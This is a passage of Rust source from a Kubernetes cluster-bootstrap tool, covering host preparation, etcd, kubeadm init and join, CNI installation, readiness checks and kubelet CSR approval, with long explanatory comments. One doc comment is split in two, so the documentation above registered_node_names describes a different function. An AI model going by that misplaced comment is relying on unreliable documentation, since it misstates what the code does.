    // Same `Progress` convention as `provision_and_apply` above (and
    // `kindmode`'s own `create`) — one spinner per logical stage, not per
    // host/command. This is a SEPARATE `Progress` instance: `cluster apply
    // -f` reaches this function directly, without ever going through
    // `provision_and_apply`'s own progress block.
    let mut p = output::Progress::new();

    // The plan BEFORE the first step — the question a spinner doesn't answer
    // is "how much is left", and here each step takes minutes. The titles are
    // the SAME ones the `p.step` calls below use (same translation key, same
    // interpolation): two lists saying the same thing in different words would
    // be two things to keep in sync, and this repo already paid for that with
    // `CONVERGING_KINDS`. The conditional steps only appear when the condition
    // that creates them is true, otherwise the plan would promise work nobody
    // is going to do — worse than not announcing it.
    let plan = bootstrap_plan(spec, wait_ready);
    p.plan(&plan);

    p.step(
        &super::po::tf(
            "Preparing {n} host(s)",
            &[("n", &all_hosts.len().to_string())],
        ),
        "🔧",
    );
    // Gap closed: host prep used to run sequentially, one SSH round-trip at a
    // time, even though each host is entirely independent (separate SSH
    // session, separate `apt`/`dpkg` state, no shared mutable data) — an
    // N-host cluster paid N × (apt update + package install + delonix-cri
    // deploy) back to back instead of in parallel. `std::thread::scope` lets
    // the closures borrow `spec`/`cri_bin`/`cri_service` directly (no `Clone`
    // needed beyond the already-owned `SshTarget`/label per host). Unlike the
    // old fail-fast loop (stop at the first bad host, others never attempted),
    // every host is now prepared regardless of the others' outcome and ALL
    // failures are reported together — strictly more useful for an operator
    // fixing a multi-host manifest than discovering one broken host per run.
    let (errors, identities) = std::thread::scope(|scope| {
        let handles: Vec<_> = all_hosts
            .iter()
            .map(|(h, role)| {
                let target = target_for(h, &spec.ssh);
                let label = h.label();
                let prep = HostPrep {
                    k8s_version: spec.k8s_version.as_deref(),
                    cri_bin: &cri_bin,
                    cri_service: &cri_service,
                    cli_bin: &cli_bin,
                    profile: &spec.cni,
                    preflight_script: preflight_script.as_deref(),
                    role,
                };
                scope.spawn(move || {
                    let outcome = prepare_host(&target, &label, &prep);
                    (label, outcome)
                })
            })
            .collect();
        let mut errors: Vec<String> = Vec::new();
        let mut identities: Vec<(String, NodeIdentity)> = Vec::new();
        for h in handles {
            match h.join() {
                Ok((label, Ok(id))) => identities.push((label, id)),
                Ok((_, Err(e))) => errors.push(e.to_string()),
                Err(_) => errors.push(super::po::t("host prep thread panicked").to_string()),
            }
        }
        (errors, identities)
    });
    combine_host_prep_errors(errors)?;
    // AFTER every host is prepared and BEFORE `kubeadm init`: uniqueness is a
    // property of the set, so no single node's preflight can answer it, and
    // refusing here means nothing was bootstrapped onto machines Kubernetes
    // cannot tell apart.
    let (unmeasured, distinct) = check_distinct_node_identities(&identities);
    if !unmeasured.is_empty() {
        // Said out loud, because the alternative is a check that is trusted
        // for a guarantee it did not give. «I could not measure this» is not
        // «these are distinct».
        output::warn(&super::po::tf(
            "node identity not fully verified: {what}. Kubernetes requires a unique hostname, MAC and \
             product_uuid per node; what could be read was compared and did not collide, and what is \
             listed here was not read at all",
            &[("what", &unmeasured.join("; "))],
        ));
    }
    distinct?;
    p.ok();

    // Dedicated etcd cluster (`etcd.mode: external`) — bootstrapped BEFORE
    // `kubeadm init` needs its endpoints/PKI. `validate()` already guarantees
    // `spec.etcd.hosts` is non-empty and odd-sized here (or exactly 1, for
    // dev/test, which gets a loud non-HA warning).
    let (etcd_endpoints, etcd_pki_dir): (Vec<String>, Option<PathBuf>) = if spec.etcd.mode
        == "external"
    {
        if spec.etcd.hosts.len() == 1 {
            output::warn(super::po::t(
                    "etcd.hosts has only 1 member — no HA (a single etcd node is a single point of failure)",
                ));
        }
        p.step(super::po::t("Bootstrapping the etcd cluster"), "🗄️");
        let members: Vec<(String, SshTarget)> = spec
            .etcd
            .hosts
            .iter()
            .map(|h| (h.label(), target_for(h, &spec.ssh)))
            .collect();
        let result = etcd::bootstrap_etcd_cluster(name, &members, spec.k8s_version.as_deref())?;
        p.ok();
        (result.endpoints, Some(result.pki_dir))
    } else {
        (Vec::new(), None)
    };

    let cp1 = &spec.control_plane.hosts[0];
    let cp1_target = target_for(cp1, &spec.ssh);
    let endpoint = spec
        .control_plane_endpoint
        .clone()
        .unwrap_or_else(|| cp1.ip.clone());

    // BEFORE `kubeadm init`, and before any control-plane join, because the
    // `--config` rendered below NAMES these three files in
    // `apiServer.extraArgs` — and a flag naming a file that is not there is
    // not a degraded API server, it is one that exits at startup and keeps
    // exiting. `kubeadm init` would then sit at `wait-control-plane` until it
    // timed out, which is exactly the half-built state B9 exists to detect
    // and would now have to clean up.
    //
    // On EVERY control-plane host, not just the leader: a host that joins with
    // `kubeadm join --control-plane` builds its own API server static pod from
    // the ClusterConfiguration stored in the cluster, extraArgs and all, so
    // the second control plane needs the same three files as the first and
    // nobody passes them to it.
    //
    // Workers get nothing from this: they run no API server.
    p.step(
        super::po::t("Installing the control-plane security files"),
        "🔐",
    );
    let security_files = control_plane_security_files(&cp1_target)?;
    for h in &spec.control_plane.hosts {
        install_control_plane_security_files(
            &target_for(h, &spec.ssh),
            &h.label(),
            &security_files,
        )?;
    }
    // An existing control plane's static pod manifest was generated before
    // these flags existed, so the files just installed are INERT there until
    // the manifests are regenerated. Saying so is the whole reason this check
    // exists: the alternative is a step that reports a hardening which did
    // not happen, which is the defect this audit has now found three times.
    if apiserver_reads_the_security_files(&cp1_target) == Some(false) {
        output::warn(&super::po::tf(
            "[{host}] the control plane is already running and its kube-apiserver manifest does not read these files yet — they are installed but NOT in force: Secrets stay in plaintext, every namespace stays `privileged`, and nothing is audited. Regenerating the control-plane manifests is what applies them (`kubeadm upgrade apply` on the leader, i.e. `delonix cluster upgrade`); a cluster created by this apply gets them from the start",
            &[("host", &cp1.label())],
        ));
    }
    output::info(&if security_files.encryption_key_reused {
        super::po::tf(
            "Secret encryption: reusing the key already on {host} ({n} control-plane(s))",
            &[
                ("host", &cp1.label()),
                ("n", &spec.control_plane.hosts.len().to_string()),
            ],
        )
    } else {
        super::po::tf(
            "Secret encryption: a new secretbox key, installed on {n} control-plane(s)",
            &[("n", &spec.control_plane.hosts.len().to_string())],
        )
    });
    p.ok();

    p.step(
        super::po::t("Bootstrapping control-plane (kubeadm init)"),
        "🕹️",
    );
    if let Some(dir) = &etcd_pki_dir {
        etcd::push_etcd_client_pki(&cp1_target, dir)?;
    }
    let info = kubeadm_init(&cp1_target, &cp1.label(), &endpoint, spec, &etcd_endpoints)?;
    p.ok();

    // The kubeconfig is cached the moment `admin.conf` exists, and not after
    // the cluster converges, because every step below can fail and every one
    // of those failures is diagnosed THROUGH this file. `kubectl_passthrough`
    // resolves `<root>/clusters/<name>-kubeconfig.yaml`, so fetching it last
    // made DX-6704's own advice — «look with `delonix cluster --name {name} -n {ns}
    // describe daemonset {ds}`» — answer DX-1000 "no kubeconfig for cluster"
    // every single time it was printed. Measured 2026-10-20 on a 3+2 VM
    // cluster whose flannel agents never came up: the error named two
    // commands, the cluster directory held `id_ed25519`, `id_ed25519.pub`
    // and `network-profile.json`, and neither command could run.
    //
    // Nothing is re-read later: `admin.conf` is written once by `kubeadm
    // init` with the control-plane endpoint already baked in, and a join
    // does not change it — so the bytes cached here are the bytes the old
    // code cached at the end.
    //
    // A failure HERE is still a failure of the whole bootstrap, not a
    // warning: it means the control-plane that was just created cannot be
    // reached or the state root cannot be written, and installing a pod
    // network on top of that would only produce a second, worse error.
    p.step(super::po::t("Fetching kubeconfig"), "📇");
    let kubeconfig_path = fetch_kubeconfig(&cp1_target, name, takeover)?;
    p.ok();

    // `spec.cni` used to be validated by round-trip and then never read again
    // anywhere in this function — every cluster bootstrapped through this
    // path stayed `NotReady` forever, with nothing but a manual
    // `kubectl apply -f <cni>.yaml` able to fix it (see the KaaS capability
    // audit, docs/discovery/kaas-matrix-2026-10-08.md, gap #1). This step is
    // the SINGLE-node `default`: a plain bridge CNI gives that one node working
    // pod networking (the same conflist delonix-cri's own root-CNI path uses
    // for every pod sandbox — ADR-0074), but has nothing that routes pod
    // traffic BETWEEN nodes. A MULTI-node `cni: default` no longer reaches here
    // — `net_profiles::resolved_profile` turns it into Cilium (#799), which
    // takes the profile step just below — and `cni: none` is the operator
    // saying they bring their own.
    if installs_default_cni(spec) {
        p.step(
            super::po::t("Installing the default CNI (bridge, single node)"),
            "🔌",
        );
        ensure_single_node_cni(&cp1_target, &spec.pod_subnet)?;
        p.ok();
    }

    // The selectable profiles — the step that closes the gap above for more
    // than one node. HERE, between `init` and the joins, on purpose: a node
    // that joins a cluster whose pod network is already installed gets the
    // agent scheduled onto it as part of joining, instead of sitting
    // `NotReady` until something notices.
    if installs_profile(spec) {
        install_network_profile(&cp1_target, name, spec, &endpoint, &mut p)?;
    }

    if spec.control_plane.hosts.len() > 1 {
        p.step(
            &super::po::tf(
                "Joining {n} more control-plane(s)",
                &[("n", &(spec.control_plane.hosts.len() - 1).to_string())],
            ),
            "🎮",
        );
        for h in &spec.control_plane.hosts[1..] {
            let target = target_for(h, &spec.ssh);
            if let Some(dir) = &etcd_pki_dir {
                etcd::push_etcd_client_pki(&target, dir)?;
            }
            kubeadm_join(&target, &h.label(), &endpoint, &info, true)?;
        }
        p.ok();
    }
    if !spec.workers.hosts.is_empty() {
        p.step(
            &super::po::tf(
                "Joining {n} worker(s)",
                &[("n", &spec.workers.hosts.len().to_string())],
            ),
            "🚜",
        );
        for h in &spec.workers.hosts {
            let target = target_for(h, &spec.ssh);
            kubeadm_join(&target, &h.label(), &endpoint, &info, false)?;
        }
        p.ok();
    }

    // Whether this run actually OBSERVED every node Ready — the one thing
    // that is allowed to make the final line below say "ready". `None` =
    // never checked (the historical `cluster apply -f` timing, which passes
    // `wait_ready: false` on purpose — see `apply()`'s own comment); `Some`
    // = checked, with the true/false from `wait_for_cluster_ready` itself.
    let expected = spec.control_plane.hosts.len() + spec.workers.hosts.len();
    let confirmed_ready = if installs_profile(spec) {
        // A profile waits on BOTH halves — its own agent on every node and
        // every node `Ready` — and a timeout is an ERROR, not a warning. The
        // engine installed this pod network; "I applied it and did not look"
        // is not a report it is allowed to make. The deadline is longer than
        // the historical 180s because the first thing a fresh agent does is
        // pull its own image on every node.
        let profile = super::net_profiles::resolved_profile(&spec.cni, &spec.mode, expected as u32)
            .unwrap_or(super::net_profiles::Profile::None);
        p.step(
            &super::po::tf(
                "Waiting for the {cni} pod network and all nodes to be Ready",
                &[("cni", profile.name())],
            ),
            "⏳",
        );
        let r = net_profiles_install::wait_until_ready(
            &cp1_target,
            name,
            profile,
            expected as u32,
            Duration::from_secs(420),
        )?;
        p.ok();
        output::info(&super::po::tf(
            "{cni} agent Ready on {ar}/{ad} node(s); {nr}/{nt} node(s) Ready",
            &[
                ("cni", profile.name()),
                ("ar", &r.agents_ready.to_string()),
                ("ad", &r.agents_desired.to_string()),
                ("nr", &r.nodes_ready.to_string()),
                ("nt", &r.nodes_total.to_string()),
            ],
        ));
        // The distinction the readiness predicate stopped letting decide the
        // verdict is SAID instead. A cordoned node has a working pod network
        // — that is why it counts above — but the operator still has to know
        // that nothing new will schedule onto it until it is uncordoned, and
        // a bootstrap that found one is usually a re-`apply` over a cluster
        // whose `upgrade` did not finish.
        if r.nodes_cordoned > 0 {
            output::warn(&super::po::tf(
                "{n} of those node(s) are cordoned (Ready,SchedulingDisabled) — their pod \
                 network is up, but nothing new will schedule there until you uncordon them: \
                 `delonix cluster --name {name} uncordon <node>`",
                &[("n", &r.nodes_cordoned.to_string()), ("name", name)],
            ));
        }
        Some(true)
    } else if waits_for_ready(spec, wait_ready) {
        p.step(super::po::t("Waiting for all nodes to be Ready"), "⏳");
        let ready = wait_for_cluster_ready(&cp1_target, name, expected, Duration::from_secs(180))?;
        p.ok();
        Some(ready)
    } else {
        None
    };

    // `serverTLSBootstrap: true` in the rendered `KubeletConfiguration` made
    // every kubelet ask for a serving certificate instead of self-signing one.
    // Nobody approves those by default, and the kubelet does not fall back, so
    // this is where the other half happens.
    //
    // AFTER the readiness block on purpose: a kubelet files its serving CSR
    // when it registers, so the CSRs exist once the nodes do. On the
    // `wait_ready: false` path the nodes may not have registered yet and there
    // is simply nothing to approve — said in the warning below rather than
    // papered over, because the operator then has to come back to it.
    let registered = registered_node_names(&cp1_target);
    match approve_kubelet_serving_csrs(&cp1_target, &registered) {
        Ok(0) => {
            // Zero is normal on a re-`apply` (already approved) and abnormal
            // on a first one, and this engine cannot tell the two apart
            // without state it does not keep. Said once, quietly, naming where
            // to look.
            output::info(super::po::t(
                "no pending kubelet serving certificate requests to approve (already approved, \
                 or the nodes have not registered yet — `kubectl get csr`)",
            ));
        }
        Ok(n) => output::info(&super::po::tf(
            "approved {n} kubelet serving certificate request(s)",
            &[("n", &n.to_string())],
        )),
        Err(e) => output::warn(&super::po::tf(
            "could not approve the kubelet serving certificate requests: {e}. Those kubelets \
             asked the cluster for a serving certificate (serverTLSBootstrap) and do NOT fall \
             back to a self-signed one, so `kubectl logs` and `kubectl exec` against them will \
             fail until the requests are approved: `delonix cluster --name {name} get csr`, \
             then `... certificate approve <name>`",
            &[("e", &e.to_string()), ("name", name)],
        )),
    }

    // The line this replaces said "ready" unconditionally — even on the
    // historical `wait_ready: false` path, where readiness is never even
    // looked at, and even when `wait_for_cluster_ready` itself had just
    // warned that 0 of N nodes converged. `kubeadm join` returning success
    // means bootstrapped, not Ready; conflating the two is the exact
    // "relato desonesto" this repo's own doctrine rejects elsewhere — see
    // the KaaS capability audit's gap #1.
    match confirmed_ready {
        // `cni: none` is never waited on (`waits_for_ready`), and it gets its own
        // line: «readiness was not checked» would read as if checking could help.
        None if spec.cni == "none" => output::info(&super::po::tf(
            "cluster \"{name}\" bootstrapped with no CNI (`cni: none`) — every node stays \
             NotReady until you apply one: `delonix cluster --name {name} apply -f <cni>.yaml`",
            &[("name", name)],
        )),
        Some(true) => output::info(&super::po::tf(
            "cluster \"{name}\" ready",
            &[("name", name)],
        )),
        Some(false) => output::info(&super::po::tf(
            "cluster \"{name}\" bootstrapped — not all nodes reported Ready (see the warning \
             above); check with `delonix cluster --name {name} get nodes`",
            &[("name", name)],
        )),
        None => output::info(&super::po::tf(
            "cluster \"{name}\" bootstrapped — readiness was not checked (pass --wait, or run \
             `delonix cluster --name {name} get nodes` yourself)",
            &[("name", name)],
        )),
    }
    println!("kubeconfig: {}", kubeconfig_path.display());
    println!("export KUBECONFIG={}", kubeconfig_path.display());
    Ok(())
}

/// Polls `kubectl get nodes` on the control-plane until all `expected` nodes
/// report `Ready` (CNI installed and functional) or `timeout` elapses.
/// Returns `Ok(true)` when every node converged, `Ok(false)` when SOME did
/// (a legitimate "still converging" case — slow image pulls, a CNI
/// DaemonSet not yet scheduled — not a reason to fail a bootstrap that
/// The node names the CLUSTER has registered — the authority on which nodes
/// exist, as opposed to the manifest, which says which were asked for.
///
/// Empty on any failure, and that is the safe direction: an empty node list
/// approves nothing. A CSR approved because this call silently returned
/// something wrong would be the one mistake here with a security cost.
fn registered_node_names(cp1: &SshTarget) -> Vec<String> {
    remote::ssh_run(
        cp1,
        "kubectl --kubeconfig=/etc/kubernetes/admin.conf get nodes \
         -o jsonpath='{range .items[*]}{.metadata.name}{\"\\n\"}{end}' 2>/dev/null",
    )
    .map(|out| {
        out.lines()
            .map(str::trim)
            .filter(|l| !l.is_empty())
            .map(str::to_string)
            .collect()
    })
    .unwrap_or_default()
}

/// The signer whose CSRs this engine will approve, and ONLY this one.
const KUBELET_SERVING_SIGNER: &str = "kubernetes.io/kubelet-serving";

/// One line per CSR, tab-separated, from the `kubectl` call in
/// [`approve_kubelet_serving_csrs`]. A named constant because the parser below
/// and the command that produces its input have to agree on the column order,
/// and they are forty lines apart.
const CSR_COLUMNS: &str = "{.metadata.name}{\"\\t\"}{.spec.signerName}{\"\\t\"}\
                           {.spec.username}{\"\\t\"}{.status.conditions[*].type}";

/// Decides which kubelet serving CSRs to approve: pure, so the decision can be
/// tested without a cluster.
///
/// `kubeletConfiguration.serverTLSBootstrap` makes every kubelet ask the
/// cluster for a serving certificate instead of self-signing one, and the
/// kube-controller-manager's built-in approver deliberately does NOT approve
/// those: «the CSR approving controllers implemented in core Kubernetes do not
/// approve node serving certificates», for the sound reason that a node that
/// can ask for any name could ask for another node's. Somebody has to decide,
/// and here the somebody is the apply that just built the cluster.
///
/// Three conditions, all required:
///
/// 1. the signer is `kubernetes.io/kubelet-serving` — a client-certificate CSR
///    (`kubernetes.io/kube-apiserver-client-kubelet`) is a different thing with
///    a different blast radius and is never touched here;
/// 2. the requesting identity is `system:node:<X>` where `X` is a node THIS
///    CLUSTER has registered, taken from `kubectl get nodes` rather than from
///    the manifest — a manifest host may be named by IP while the node
///    registers under its hostname, so matching labels would silently approve
///    nothing on exactly the clusters that need it most;
/// 3. the CSR is still pending, i.e. carries no condition. Re-approving is not
///    harmful but a second `apply` reporting that it approved certificates it
///    did not is the kind of small dishonesty this repo audits itself for.
///
/// # What this does NOT check, and why that is stated rather than hidden
///
/// It does not parse `spec.request` to verify that the SANs inside the CSR
/// name that node and no other. A production approver controller does; doing
/// it here means an ASN.1 parse of a PEM blob, which is a dependency and a
/// decoder this binary does not have. So the guarantee is «the requester holds
/// the client credentials of a node this cluster registered», not «the
/// certificate it asked for describes that node». That is materially stronger
/// than blanket approval and materially weaker than a real approver, and an
/// operator who needs the stronger property should run one and leave this
/// alone.
///
/// This engine does hold the stronger line where it can: `node_enroll`'s own
/// CA ignores what a CSR claims and issues for the TOKEN's identity («the
/// subject is the token's identity, whatever the CSR claims»). That doctrine
/// is unavailable here for a structural reason, not a lazy one — the signer is
/// the kube-controller-manager and this engine is only an approver, so it can
/// say yes or no to a request and cannot rewrite its subject.
pub(crate) fn csrs_to_approve(csr_listing: &str, node_names: &[String]) -> Vec<String> {
    csr_listing
        .lines()
        .filter_map(|line| {
            let mut cols = line.split('\t');
            let name = cols.next()?.trim();
            let signer = cols.next()?.trim();
            let username = cols.next()?.trim();
            // Absent when the CSR is pending: `{.status.conditions[*].type}`
            // renders nothing at all, so the column may be missing entirely
            // rather than empty.
            let conditions = cols.next().unwrap_or("").trim();
            if name.is_empty() || signer != KUBELET_SERVING_SIGNER || !conditions.is_empty() {
                return None;
            }
            // `strip_prefix` and then an EXACT match against the node list:
            // `starts_with("system:node:")` plus a `contains` of the node name
            // would accept `system:node:evil-cp1` for a cluster holding `cp1`.
            let node = username.strip_prefix("system:node:")?;
            node_names
                .iter()
                .any(|n| n == node)
                .then(|| name.to_string())
        })
        .collect()
}

/// Approves the kubelet serving CSRs of the nodes this cluster registered —
/// the second half of `serverTLSBootstrap: true`.
///
/// NOT fatal when it fails. The cluster is up by the time this runs and its
/// certificates are a hardening step, so a failure here must not make a
/// successful bootstrap report failure. It is a LOUD warning instead, naming
/// the command, because an unapproved CSR leaves that kubelet with no serving
/// certificate at all and `kubectl logs`/`exec` against it stop working: the
/// operator has to know, even though the apply succeeded.
fn approve_kubelet_serving_csrs(cp1: &SshTarget, node_names: &[String]) -> Result<usize> {
    const KUBECTL: &str = "kubectl --kubeconfig=/etc/kubernetes/admin.conf";
    let listing = remote::ssh_run(
        cp1,
        &format!("{KUBECTL} get csr -o jsonpath='{{range .items[*]}}{CSR_COLUMNS}{{\"\\n\"}}{{end}}' 2>/dev/null"),
    )?;
    let names = csrs_to_approve(&listing, node_names);
    if names.is_empty() {
        return Ok(0);
    }
    // One call for all of them: `kubectl certificate approve` takes several
    // names, and N round-trips over ssh for N nodes is N times the latency for
    // no gain.
    remote::ssh_run(
        cp1,
        &format!("{KUBECTL} certificate approve {}", names.join(" ")),
    )?;
    Ok(names.len())
}

/// otherwise succeeded). `Err` only when NOT EVEN ONE node reached `Ready`
/// by the deadline: `kubeadm join` succeeding on every host and zero of
/// them ever going `Ready` is the exact signature of a CNI that was never
/// applied at all (see the KaaS capability audit's gap #1) — a structurally
/// different, worse case than "slow", and the caller used to report BOTH as
/// success.
fn wait_for_cluster_ready(
    cp1: &SshTarget,
    cluster_name: &str,
    expected: usize,
    timeout: Duration,
) -> Result<bool> {
    let deadline = std::time::Instant::now() + timeout;
    loop {
        let out = remote::ssh_run(
            cp1,
            "kubectl --kubeconfig=/etc/kubernetes/admin.conf get nodes --no-headers 2>/dev/null",
        )
        .unwrap_or_default();
        // Asked of the STATUS column's PARTS: a cordoned node prints
        // `Ready,SchedulingDisabled` and used to be counted as NOT Ready
        // here, which at 0 of N made this function return the error below —
        // «has no working pod network» — about a cluster whose network was
        // fine and whose nodes were merely mid-`drain`. One predicate, shared
        // with `net_profiles_install::parse_readiness`, which asks the same
        // question on the other wait path. See `node_line_is_ready`.
        let ready = out
            .lines()
            .filter(|l| net_profiles_install::node_line_is_ready(l))
            .count();
        if ready >= expected && expected > 0 {
            return Ok(true);
        }
        if std::time::Instant::now() >= deadline {
            output::warn(&super::po::tf(
                "cluster \"{name}\": only {ready}/{n} node(s) Ready after the wait — the cluster \
                 is bootstrapped, the CNI may still be converging",
                &[
                    ("name", cluster_name),
                    ("ready", &ready.to_string()),
                    ("n", &expected.to_string()),
                ],
            ));
            if ready == 0 {
                return Err(Error::Invalid(super::po::tf(
                    "cluster \"{name}\": 0/{n} node(s) ever reached Ready — the cluster is \
                     bootstrapped (kubeadm join succeeded everywhere) but has no working pod \
                     network; apply a CNI by hand (`KUBECONFIG=... kubectl apply -f <cni>.yaml` \
                     on the control-plane) and re-run with --wait, or check \
                     `kubectl get nodes`/`kubectl describe node` yourself",
                    &[("name", cluster_name), ("n", &expected.to_string())],
                )));
            }
            return Ok(false);
        }
        std::thread::sleep(Duration::from_secs(5));
    }
}

/// The "default" CNI for a cluster with EXACTLY one node total: a plain
/// bridge + host-local IPAM conflist at `/etc/cni/net.d/10-bridge.conflist`.
/// This is not new networking mechanism — it is the identical conflist
/// `delonix-cri`'s own root-mode pod-sandbox path already requires and reads
/// (ADR-0074; the AGENTS.md section on fixing the root-CNI bridge has this
/// exact shape live-validated against a real kubelet) — wiring it into the
/// bootstrap, not inventing it. Also removes the default
/// `node-role.kubernetes.io/control-plane` taint (mirrors kind-mode's own
/// `cfg.workers == 0` branch in `kindmode.rs`): without it nothing
/// user-facing — not even CoreDNS — ever schedules onto a control-plane-only
/// node.
///
/// Idempotent: writing the same file twice and re-applying `kubectl taint
/// ... -` on an already-untainted node are both no-ops.
///
/// Scope, deliberately: multi-node clusters do not call this (see the call
/// site) — a plain bridge CNI has no mechanism to route pod traffic between
/// nodes, and shipping that silently would trade one broken promise for
/// another, just quieter.
///
/// `pod_subnet` is `single_node_bridge_conflist`'s only moving part, kept
/// pure and separate so the JSON shape is unit-tested without SSH.
fn single_node_bridge_conflist(pod_subnet: &str) -> String {
    format!(
        "{{\"cniVersion\":\"1.0.0\",\"name\":\"bridge\",\"plugins\":[\
         {{\"type\":\"bridge\",\"bridge\":\"cni0\",\"isGateway\":true,\"ipMasq\":true,\
         \"hairpinMode\":true,\"ipam\":{{\"type\":\"host-local\",\
         \"ranges\":[[{{\"subnet\":\"{pod_subnet}\"}}]],\"routes\":[{{\"dst\":\"0.0.0.0/0\"}}]}}}},\
         {{\"type\":\"portmap\",\"capabilities\":{{\"portMappings\":true}}}}]}}"
    )
}

fn ensure_single_node_cni(cp1: &SshTarget, pod_subnet: &str) -> Result<()> {
    let conflist = single_node_bridge_conflist(pod_subnet);
    let tmp = delonix_state::write_private_temp("delonix-10-bridge.conflist", conflist.as_bytes())
        .map_err(|e| {
            Error::Invalid(format!(
                "{}: {e}",
                super::po::t("writing the default CNI conflist")
            ))
        })?;
    // Staged under a path of this operation's own, like every other upload here
    // (`stage_and_install`): a single-node cluster cannot race itself, but a
    // FIXED `/tmp` name on a shared node is guessable by any local user there,
    // which is the same reason the local side above uses `write_private_temp`.
    let outcome = stage_and_install(cp1, &tmp, "delonix-10-bridge.conflist", |staged| {
        format!(
            "mkdir -p /etc/cni/net.d && \
             mv {staged} /etc/cni/net.d/10-bridge.conflist && \
             KUBECONFIG=/etc/kubernetes/admin.conf kubectl taint nodes --all \
             node-role.kubernetes.io/control-plane- >/dev/null 2>&1; true"
        )
    });
    let _ = std::fs::remove_file(&tmp);
    outcome.map_err(|e| Error::Invalid(format!("the default CNI conflist: {e}")))?;
    Ok(())
}

/// Installs the selected pod-network PROFILE on a freshly `kubeadm init`-ed
/// control-plane, and records what was installed.
///
/// Order, and why each step is where it is:
///
/// 1. **Refuse a profile change first.** A cluster that already runs another
///    CNI is left exactly as it is (DX-6703) — before an artefact is fetched,
///    before a byte is sent. There is no in-place migration here, and
///    discovering that halfway through would leave two owners of the pod
///    network.
/// 2. **A re-run of the SAME profile is allowed through**, because
///    `kubectl apply` is idempotent and re-applying is how a half-finished
///    install is resumed. This is the idempotency this step offers: not a
///    `check` that skips, but an apply that converges.
/// 3. **Fetch and verify, then render, then apply.** The artefact is proven
///    against its pinned digest on the HOST (`fetch_artefact`), so nothing
///    unverified ever reaches a node.
/// 4. **Record last.** The record is what this engine MEANT; it is written
///    after the apply so a failed apply does not leave a record claiming
///    success. The live cluster is always the authority
///    (`observed_profile`), and the two together are what `cluster network
///    status` compares.
///
/// The control-plane taint is removed only for a single-node cluster, mirroring
/// `ensure_single_node_cni`: with workers present, a tainted control-plane is
/// the correct, intended topology.
fn install_network_profile(
    cp1: &SshTarget,
    name: &str,
    spec: &ClusterSpec,
    endpoint: &str,
    p: &mut output::Progress,
) -> Result<()> {
    let nodes = spec
        .control_plane
        .count()
        .saturating_add(spec.workers.count());
    let plan = network_plan(spec, nodes)?;
    let profile = plan.profile;

    // (1) the cluster's own answer wins over our manifest.
    let installed = net_profiles_install::observed_profile(cp1);
    super::net_profiles::check_profile_change(&installed, profile)?;

    p.step(
        &super::po::tf(
            "Installing the {cni} pod network",
            &[("cni", profile.name())],
        ),
        "🔌",
    );
    let artefact = profile
        .artefact()
        .ok_or_else(|| Error::Invalid("profile has no artefact".to_string()))?;
    let path = net_profiles_install::fetch_artefact(&artefact, plan.offline)?;
    let mut yaml = net_profiles_install::render(&plan, &path)?;
    // Cilium's kube-proxy replacement cannot reach the apiserver through a
    // Service it is replacing, so it has to be told the real endpoint. That
    // is a CLUSTER fact, not a profile fact, which is why it is appended here
    // and not inside the (host-agnostic) value list.
    if profile == super::net_profiles::Profile::Cilium && plan.skips_kube_proxy() {
        yaml = net_profiles_install::with_api_server(&yaml, endpoint);
    }
    net_profiles_install::apply_manifest(cp1, profile.name(), &yaml)?;
    if nodes == 1 {
        remote::ssh_run(
            cp1,
            "KUBECONFIG=/etc/kubernetes/admin.conf kubectl taint nodes --all \
             node-role.kubernetes.io/control-plane- >/dev/null 2>&1; true",
        )
        .map_err(|e| Error::Invalid(format!("removing the control-plane taint: {e}")))?;
    }
    p.ok();

    if plan.multus {
        p.step(super::po::t("Installing Multus"), "🧩");
        let m = super::net_profiles::multus_artefact();
        let mpath = net_profiles_install::fetch_artefact(&m, plan.offline)?;
        let myaml = std::fs::read_to_string(&mpath)
            .map_err(|e| Error::Invalid(format!("reading the Multus manifest: {e}")))?;
        net_profiles_install::apply_manifest(cp1, "multus", &myaml)?;
        p.ok();
    }

    net_profiles_install::write_record(
        name,
        &net_profiles_install::ProfileRecord {
            cni: profile.name().to_string(),
            version: profile.version().to_string(),
            dataplane: plan.dataplane.to_string(),
            kube_proxy: plan.kube_proxy.to_string(),
            mtu: plan.mtu,
            pod_subnet: net_profiles_install::cidr_text(plan.pod_subnet),
            service_subnet: net_profiles_install::cidr_text(plan.service_subnet),
            multus: plan.multus,
            hubble: plan.hubble,
            artefact_sha256: artefact.sha256.to_string(),
        },
    )?;
    Ok(())
}

// ---------------------------------------------------------------------------
// `delonix cluster kubeadm` — provisions VMs + calls `apply_one`
// ---------------------------------------------------------------------------

struct ProvisionArgs {
    name: String,
    /// From [`resolve_node_backend`]: the backend every VM of the cluster is
    /// created with, `None` for whatever `vm create` picks.
    node_backend: Option<&'static str>,
    control_plane: u32,
    workers: u32,
    vm_image: Option<String>,
    network: String,
    ssh_key: Option<PathBuf>,
    vcpus: u32,
    memory: String,
    k8s_version: Option<String>,
    pod_subnet: String,
    service_subnet: String,
    /// `--cni`/`spec.cni`, validated by `net_profiles::validate` before any VM
    /// is created.
    cni: String,
    /// The `spec.network` equivalents of the `--cni-*` flags. Named `net_block`
    /// and not `network` because `network` here is already the name of the VM
    /// network the nodes are attached to — two different networks, and the
    /// collision is exactly the kind that produces a cluster wired to the
    /// wrong one.
    net_block: NetworkBlock,
    boot_timeout: u64,
    copy_kubeconfig: bool,
    /// `None`/`Some(0)` = stacked etcd (default, unchanged). `Some(n >= 1)` =
    /// auto-provision `n` more VMs as a dedicated etcd cluster (odd `n` for a
    /// well-defined quorum, or exactly 1 for dev/test — see `validate()`).
    etcd_cluster: Option<u32>,
    /// `--cri-bin`: the `delonix-cri` to install (else resolved, see `resolve_cri_bin`).
    cri_bin: Option<PathBuf>,
    /// `--use-context`: make this cluster the one a bare `kubectl` talks to,
    /// even when `~/.kube/config` already points somewhere usable. Carried as
    /// a `bool` here to match the flag, and turned into a
    /// [`ContextTakeover`] at the single place that consumes it.
    use_context: bool,
}

/// Deterministic VM names of a role (`<cluster>-cp1`, `<cluster>-w1`, ...).
fn vm_names(cluster_name: &str, role: &str, count: u32) -> Vec<String> {
    (1..=count)
        .map(|i| format!("{cluster_name}-{role}{i}"))
        .collect()
}

/// The inverse of `vm_names`/the `<name>-lb` literal `provision_and_apply`
/// writes: does `vm_name` belong to the cluster `cluster_name` provisioned?
/// PURE, so the naming convention this file has in TWO places (the names it
/// writes, and now the names a destroy has to find) cannot quietly drift
/// apart from a single string literal changing in only one of them.
pub(crate) fn is_cluster_vm(vm_name: &str, cluster_name: &str) -> bool {
    let Some(rest) = vm_name.strip_prefix(cluster_name) else {
        return false;
    };
    let Some(suffix) = rest.strip_prefix('-') else {
        return false;
    };
    suffix == "lb"
